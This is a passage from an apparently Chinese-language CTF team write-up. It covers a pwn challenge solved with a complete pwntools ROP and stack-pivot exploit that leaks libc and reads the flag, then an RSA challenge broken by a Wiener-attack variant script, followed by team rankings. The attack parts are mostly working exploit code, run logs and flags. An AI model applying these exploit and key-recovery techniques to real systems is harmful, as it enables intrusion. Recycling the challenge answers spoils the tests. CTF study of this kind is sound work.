payload = p64(pop_rdi_ret_elf_addr) + p64(puts_got_elf_addr) + p64(puts_plt_elf_addr) + p64(main_elf_addr) # 泄露libc_base
r.sendafter(b"welcome\n", payload)

sleep(2)

payload = cyclic(0x10)
payload += p64(rop_elf_addr - 0x8) # 注意减8，ret后rsp会自动加8的
payload += p64(leave_ret_elf_addr) # 这里是栈迁移
r.sendafter(b"showed up!\n", payload)

puts_got_libc_addr = u64(r.recv(6).ljust(8, b'\x00'))
puts_got_libc_offset = 0x87cc0
libc_base = puts_got_libc_addr - puts_got_libc_offset

print("puts_got_libc_addr", hex(puts_got_libc_addr))
print("libc_base", hex(libc_base))

pop_rsi_ret_libc_addr = libc_base + 0x110b7d
pop_rsp_ret_libc_addr = libc_base + 0x3c068

open_libc_addr = libc_base + libc.sym["open"]
read_libc_addr = libc_base + libc.sym["read"]

sleep(2)

payload = p64(pop_rdi_ret_elf_addr) + p64(rop_elf_addr + 0x8 * 6)
payload += p64(pop_rsi_ret_libc_addr) + p64(0)
payload += p64(open_libc_addr) + p64(main_elf_addr) # open()
payload += b"flag\x00\x00\x00\x00"
r.send(payload.ljust(0x48, b"\x00"))

sleep(2)

payload = cyclic(0x10)
payload += p64(rop_elf_addr - 0x8)
payload += p64(leave_ret_elf_addr)
r.send(payload)

sleep(2)

payload = p64(pop_rdi_ret_elf_addr) + p64(0)
payload += p64(pop_rsi_ret_libc_addr) + p64(safe_stack_elf_addr) # 我们这里不用write，因为这是我反复调试试错，后懒得改保持原思路的写法，即用程序自带的puts()函数来输出flag
payload += p64(pop_rdx_ret_elf_addr) + p64(8)
payload += p64(read_libc_addr) + p64(main_elf_addr)
r.send(payload.ljust(0x48, b"\x00"))

sleep(2)

payload = cyclic(0x10)
payload += p64(rop_elf_addr - 0x8)
payload += p64(leave_ret_elf_addr)
r.send(payload)
r.send(p64(puts_G_elf_addr))

sleep(2)

payload = p64(pop_rdi_ret_elf_addr) + p64(3)
payload += p64(pop_rsi_ret_libc_addr) + p64(rop_elf_addr)
payload += p64(pop_rdx_ret_elf_addr) + p64(0x38)
payload += p64(read_libc_addr) # read()
payload += p64(pop_rsp_ret_libc_addr) + p64(safe_stack_elf_addr)
r.send(payload)

sleep(2)

payload = cyclic(0x10)
payload += p64(rop_elf_addr - 0x8)
payload += p64(leave_ret_elf_addr)
r.send(payload)

log.success("flag: %r", r.recvrepeat(1))

r.interactive()
r.close()
```

**分析**

- 这里特别特别特别强调，要注意，返回main函数不能返回到init之后，要连同init之前也一起返回，不然栈结构会非常非常非常得混乱，我因为这个错误肝了很久！
- 过程详见视频，真的挺痛苦的...

##### 8. 具体攻击

```
┌──(.venv)─(kali㉿kali)-[~/Desktop/ctf/pwn/SI]
└─$ python solve.py                 
[+] Opening connection to 127.0.0.1 on port 40839: Done
[*] '/home/kali/Desktop/ctf/pwn/SI/pwn_patched'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x3fe000)
    RUNPATH:    b'.'
    Stripped:   No
[*] '/home/kali/Desktop/ctf/pwn/SI/libc.so.6'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    FORTIFY:    Enabled
    SHSTK:      Enabled
    IBT:        Enabled
[*] Loaded 7 cached gadgets for './pwn_patched'
puts_got_libc_addr 0x75997af90cc0
libc_base 0x75997af09000
[+] flag: b"\nf\x11@\nRIP : RSP... don't leave me behind... not after all the push and pop we've been through!\nRBP : I was here first! I built this stack frame for you before he ever showed up!\nf\x11@\nRIP : RSP... don't leave me behind... not after all the push and pop we've been through!\nRBP : I was here first! I built this stack frame for you before he ever showed up!\nf\x11@\nRIP : RSP... don't leave me behind... not after all the push and pop we've been through!\nRBP : I was here first! I built this stack frame for you before he ever showed up!\nXSWCTF{St4ck_P1vot1N6_wa_Kan7An_a2a92578fb01}\nRIP : RSP... don't leave me behind... not after all the push and pop we've been through!\nRBP : I was here first! I built this stack frame for you before he ever showed up!\n"
```

---

#### 题目答案

##### 脚本

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("127.0.0.1", 40529)
# r = process(["./pwn_patched"])

elf = ELF("./pwn_patched")
libc = ELF("./libc.so.6")
rop = ROP([elf])

# gdb.attach(r, """
# b *0x401206
# """)

pop_rdi_ret_elf_addr = rop.find_gadget(["pop rdi", "ret"])[0]
pop_rdx_ret_elf_addr = rop.find_gadget(["pop rdx", "ret"])[0]
leave_ret_elf_addr = rop.find_gadget(["leave", "ret"])[0]

puts_got_elf_addr = elf.got["puts"]
puts_plt_elf_addr = elf.plt["puts"]

main_elf_addr = 0x40120E

puts_G_elf_addr = 0x401279

rop_elf_addr = 0x4048E0

safe_stack_elf_addr = rop_elf_addr + 0x700

payload = p64(pop_rdi_ret_elf_addr) + p64(puts_got_elf_addr) + p64(puts_plt_elf_addr) + p64(main_elf_addr)
r.sendafter(b"welcome\n", payload)

sleep(2)

payload = cyclic(0x10)
payload += p64(rop_elf_addr - 0x8)
payload += p64(leave_ret_elf_addr)
r.sendafter(b"showed up!\n", payload)

puts_got_libc_addr = u64(r.recv(6).ljust(8, b'\x00'))
puts_got_libc_offset = 0x87cc0
libc_base = puts_got_libc_addr - puts_got_libc_offset

print("puts_got_libc_addr", hex(puts_got_libc_addr))
print("libc_base", hex(libc_base))

pop_rsi_ret_libc_addr = libc_base + 0x110b7d
pop_rsp_ret_libc_addr = libc_base + 0x3c068

open_libc_addr = libc_base + libc.sym["open"]
read_libc_addr = libc_base + libc.sym["read"]

sleep(2)

payload = p64(pop_rdi_ret_elf_addr) + p64(rop_elf_addr + 0x8 * 6)
payload += p64(pop_rsi_ret_libc_addr) + p64(0)
payload += p64(open_libc_addr) + p64(main_elf_addr)
payload += b"flag\x00\x00\x00\x00"
r.send(payload.ljust(0x48, b"\x00"))

sleep(2)

payload = cyclic(0x10)
payload += p64(rop_elf_addr - 0x8)
payload += p64(leave_ret_elf_addr)
r.send(payload)

sleep(2)

payload = p64(pop_rdi_ret_elf_addr) + p64(0)
payload += p64(pop_rsi_ret_libc_addr) + p64(safe_stack_elf_addr)
payload += p64(pop_rdx_ret_elf_addr) + p64(8)
payload += p64(read_libc_addr) + p64(main_elf_addr)
r.send(payload.ljust(0x48, b"\x00"))

sleep(2)

payload = cyclic(0x10)
payload += p64(rop_elf_addr - 0x8)
payload += p64(leave_ret_elf_addr)
r.send(payload)
r.send(p64(puts_G_elf_addr))

sleep(2)

payload = p64(pop_rdi_ret_elf_addr) + p64(3)
payload += p64(pop_rsi_ret_libc_addr) + p64(rop_elf_addr)
payload += p64(pop_rdx_ret_elf_addr) + p64(0x38)
payload += p64(read_libc_addr)
payload += p64(pop_rsp_ret_libc_addr) + p64(safe_stack_elf_addr)
r.send(payload)

sleep(2)

payload = cyclic(0x10)
payload += p64(rop_elf_addr - 0x8)
payload += p64(leave_ret_elf_addr)
r.send(payload)

log.success("flag: %r", r.recvrepeat(1))

r.interactive()
r.close()
```

##### Flag

```flag
XSWCTF{St4ck_P1vot1N6_wa_Kan7An_a2a92578fb01}
```

---

#### 漏洞成因

1.小型栈溢出

---

#### 漏洞修复

1.严格控制输入边界，校验用户输入内容



## Crypto



### 维纳的原理是什么呢

#### 题目介绍

> **Author:** Baymax **Difficulty:** Normal
>
> <details open="" style="box-sizing: border-box; margin-bottom: 16px; padding: 12px 16px; border: 0.666667px solid rgb(77, 79, 79); border-radius: 8px; --details-border-color: #4d4f4f; --details-summary-hover: #343535; color: rgb(213, 215, 215); font-family: Lexend, -apple-system, BlinkMacSystemFont, &quot;Helvetica Neue&quot;, &quot;PingFang SC&quot;, &quot;Microsoft YaHei&quot;, &quot;Source Han Sans SC&quot;, &quot;Noto Sans CJK SC&quot;, sans-serif; font-size: 16px; font-style: normal; font-variant-ligatures: normal; font-variant-caps: normal; font-weight: 400; letter-spacing: normal; orphans: 2; text-align: start; text-indent: 0px; text-transform: none; widows: 2; word-spacing: 0px; -webkit-text-stroke-width: 0px; white-space: normal; background-color: rgb(29, 30, 30); text-decoration-thickness: initial; text-decoration-style: initial; text-decoration-color: initial;"><summary style="box-sizing: border-box; position: relative; display: flex; align-items: center; gap: 10px; cursor: pointer; font-weight: 600; list-style: none; margin-top: 0px;"><strong style="box-sizing: border-box; color: rgb(42, 229, 181); margin-top: 0px; margin-bottom: 0px;">AI Policy:</strong>A0 禁止</summary><strong style="box-sizing: border-box; margin-bottom: 0px; color: rgb(42, 229, 181);">禁止：</strong>以任何方式借助 AI 参与分析、编写或调试解题相关内容</details>
>
> 维纳的原理，你有认真看看吗（

---

#### 解题过程

##### 1. 查看题目

```python
from Crypto.Util.number import *

flag = b""
e, k = 65537, 6

p, q = getPrime(512), getPrime(512)
phi = (p - 1) * (q - 1)

N = p * q
phi_k = phi ** k

dh = getPrime(200)
assert gcd(dh, phi_k) == 1

hint = pow(dh, -1, phi_k)
c = pow(bytes_to_long(flag), e, N)
print("N = ",N)
print("e = ",e)
print("c = ",c)
print("hint = ",hint)
# N = 127018979692151185340700293864011673253121569483771907469506969731795702994229892402577599065473617676131754900382249593772416203610138222071404220108735543848380880766599785170968212746013722502497061969075222223538535331299777213660539731452917958086277263922914580993062676203793503136940811036050301447013
# e = 65537
# c = 65094437202576047160822213266851269906678324608363085121772811457580539532630883827350224297739415351075363821951677990114173970259937890878839240022245749449281031189758612855238656618566605406687812614176455003783878162216916328958623126443194735276840119478070630612507085539008605677277806369303088887936
# hint = 2734896566752877613927600209567734333420960546677680661723922861813416393906110294145543659450840187394293607847197188436828677178427514123352703701072272519784163444456013924003188366994129254883952836620935407974766704576306396811048180161652953353576644329111190632717816192399116766090993372121317548912211614625064889296074898226439860521923658053382246979476054167808738603645910645782802846449915104466703162109269218908416488480186943705308700855564526539208328436536226076579241847048489425824573500800917010220824869218345775590819876926701832971496937585538240929674930067790692960698842626161931206775189592277404865757716264904259049911489191400631276320638468932710251566782296620205655642573376721179233012061379089267127615266168580451548869773895873293088124550616234452057641816141043549182618926506128672247379242274847907797992948832565059041991772503488571544140612929165790203419319626303578609935500897203132781164529574255035391996050030491914266421568023800078214044163367895590081848206039791355904352777694359747025490690681590163380761077967136940764857147500959592977595835331095826062560909648805950233610839841991920645942401865912819270278637171824151242859081677305742093844545536579148583910695614435064360947527185793613614897876538883738068506884017834463459903366239511615921913349628963267333781104935556955655979623055123036000450564844058038114674516061851218712492424714525370382134610201995154265448083698338589034988180860776550530585025202242515053115852039143426585269256503230203358494596962930691369300553373342951540095978439831580825828419309264454219049236323860713255106174727432228974424036563415862962884999081324426823779820586688110827217494038061468151416320432354923484166804867707007402787779556414610831021794316065247565125281768045788136226189582979431710059374645640557827064551376869567
```

**分析**

- 根据题目提示，我们知道这是维纳攻击，参考以下教程

  ```html
  https://www.cnblogs.com/wandervogel/p/16805992.html
  ```

- 这题是变种，把`e/N`替换成`hint/N^6`

##### 2. 编写脚本

```python
from Crypto.Util.number import long_to_bytes
from math import isqrt

N = 127018979692151185340700293864011673253121569483771907469506969731795702994229892402577599065473617676131754900382249593772416203610138222071404220108735543848380880766599785170968212746013722502497061969075222223538535331299777213660539731452917958086277263922914580993062676203793503136940811036050301447013
e = 65537
k = 6
hint = 2734896566752877613927600209567734333420960546677680661723922861813416393906110294145543659450840187394293607847197188436828677178427514123352703701072272519784163444456013924003188366994129254883952836620935407974766704576306396811048180161652953353576644329111190632717816192399116766090993372121317548912211614625064889296074898226439860521923658053382246979476054167808738603645910645782802846449915104466703162109269218908416488480186943705308700855564526539208328436536226076579241847048489425824573500800917010220824869218345775590819876926701832971496937585538240929674930067790692960698842626161931206775189592277404865757716264904259049911489191400631276320638468932710251566782296620205655642573376721179233012061379089267127615266168580451548869773895873293088124550616234452057641816141043549182618926506128672247379242274847907797992948832565059041991772503488571544140612929165790203419319626303578609935500897203132781164529574255035391996050030491914266421568023800078214044163367895590081848206039791355904352777694359747025490690681590163380761077967136940764857147500959592977595835331095826062560909648805950233610839841991920645942401865912819270278637171824151242859081677305742093844545536579148583910695614435064360947527185793613614897876538883738068506884017834463459903366239511615921913349628963267333781104935556955655979623055123036000450564844058038114674516061851218712492424714525370382134610201995154265448083698338589034988180860776550530585025202242515053115852039143426585269256503230203358494596962930691369300553373342951540095978439831580825828419309264454219049236323860713255106174727432228974424036563415862962884999081324426823779820586688110827217494038061468151416320432354923484166804867707007402787779556414610831021794316065247565125281768045788136226189582979431710059374645640557827064551376869567
c = 65094437202576047160822213266851269906678324608363085121772811457580539532630883827350224297739415351075363821951677990114173970259937890878839240022245749449281031189758612855238656618566605406687812614176455003783878162216916328958623126443194735276840119478070630612507085539008605677277806369303088887936

a = []
num, den = hint, N ** k
while den:
    a.append(num // den)
    num, den = den, num % den

p2, p1, q2, q1 = 0, 1, 1, 0
for x in a:
    fa = x * p1 + p2
    fb = x * q1 + q2
    p2, p1, q2, q1 = p1, fa, q1, fb

    if fa == 0 or fb == 0:
        continue
    if (hint * fb - 1) % fa:
        continue

    phi_k = (hint * fb - 1) // fa

    lo, hi = 0, 1 << (phi_k.bit_length() // k + 1)
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if mid ** k <= phi_k:
            lo = mid
        else:
            hi = mid - 1
    phi = lo
    if phi ** k != phi_k:
        continue

    s = N - phi + 1
    disc = s * s - 4 * N
    if disc < 0:
        continue
    r = isqrt(disc)
    if r * r != disc:
        continue
    pp = (s + r) // 2
    qq = (s - r) // 2
    if pp * qq != N:
        continue

    d = pow(e, -1, phi)
    print(long_to_bytes(pow(c, d, N)))
    break
```

```shell
XSWCTF{w13n3r_4774ck_15_c0n71nu3d_fr4c710n}
```

##### 3. 快速解法

我们还有一种使用工具的零代码写法，适合竞赛时快速解题抢血

```shell
https://www.cnblogs.com/wandervogel/p/16805992.html
```

```shell
明文：XSWCTF{w13n3r_4774ck_15_c0n71nu3d_fr4c710n}
```

---

#### 题目答案

##### 脚本

```python
from Crypto.Util.number import long_to_bytes
from math import isqrt

N = 127018979692151185340700293864011673253121569483771907469506969731795702994229892402577599065473617676131754900382249593772416203610138222071404220108735543848380880766599785170968212746013722502497061969075222223538535331299777213660539731452917958086277263922914580993062676203793503136940811036050301447013
e = 65537
k = 6
hint = 2734896566752877613927600209567734333420960546677680661723922861813416393906110294145543659450840187394293607847197188436828677178427514123352703701072272519784163444456013924003188366994129254883952836620935407974766704576306396811048180161652953353576644329111190632717816192399116766090993372121317548912211614625064889296074898226439860521923658053382246979476054167808738603645910645782802846449915104466703162109269218908416488480186943705308700855564526539208328436536226076579241847048489425824573500800917010220824869218345775590819876926701832971496937585538240929674930067790692960698842626161931206775189592277404865757716264904259049911489191400631276320638468932710251566782296620205655642573376721179233012061379089267127615266168580451548869773895873293088124550616234452057641816141043549182618926506128672247379242274847907797992948832565059041991772503488571544140612929165790203419319626303578609935500897203132781164529574255035391996050030491914266421568023800078214044163367895590081848206039791355904352777694359747025490690681590163380761077967136940764857147500959592977595835331095826062560909648805950233610839841991920645942401865912819270278637171824151242859081677305742093844545536579148583910695614435064360947527185793613614897876538883738068506884017834463459903366239511615921913349628963267333781104935556955655979623055123036000450564844058038114674516061851218712492424714525370382134610201995154265448083698338589034988180860776550530585025202242515053115852039143426585269256503230203358494596962930691369300553373342951540095978439831580825828419309264454219049236323860713255106174727432228974424036563415862962884999081324426823779820586688110827217494038061468151416320432354923484166804867707007402787779556414610831021794316065247565125281768045788136226189582979431710059374645640557827064551376869567
c = 65094437202576047160822213266851269906678324608363085121772811457580539532630883827350224297739415351075363821951677990114173970259937890878839240022245749449281031189758612855238656618566605406687812614176455003783878162216916328958623126443194735276840119478070630612507085539008605677277806369303088887936

a = []
num, den = hint, N ** k
while den:
    a.append(num // den)
    num, den = den, num % den

p2, p1, q2, q1 = 0, 1, 1, 0
for x in a:
    fa = x * p1 + p2
    fb = x * q1 + q2
    p2, p1, q2, q1 = p1, fa, q1, fb

    if fa == 0 or fb == 0:
        continue
    if (hint * fb - 1) % fa:
        continue

    phi_k = (hint * fb - 1) // fa

    lo, hi = 0, 1 << (phi_k.bit_length() // k + 1)
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if mid ** k <= phi_k:
            lo = mid
        else:
            hi = mid - 1
    phi = lo
    if phi ** k != phi_k:
        continue

    s = N - phi + 1
    disc = s * s - 4 * N
    if disc < 0:
        continue
    r = isqrt(disc)
    if r * r != disc:
        continue
    pp = (s + r) // 2
    qq = (s - r) // 2
    if pp * qq != N:
        continue

    d = pow(e, -1, phi)
    print(long_to_bytes(pow(c, d, N)))
    break
```

##### Flag

```flag
XSWCTF{w13n3r_4774ck_15_c0n71nu3d_fr4c710n}
```

---

#### 漏洞成因

1.泄露了加密逻辑以及hint的值

---

#### 漏洞修复

1.对加密逻辑做好保护

2.严格校验输出，不泄露隐私数据



# 团队

## 名称

**Cat_l0li**



## 口号

**猫猫或许是世间真理**



## 成员

### 队长

- **Evira**

### 队员

- **daaa**
- **probie**



## 留言

### Evira

- **暂无**

### daaa

- **暂无**

### probie

- **好玩爱玩**



# 成果

截止至`2026.12.13-17.00`

## 排名

- **3 / 18**

## 解题

- **10 / 28**

## 分数

- **2863 / ?**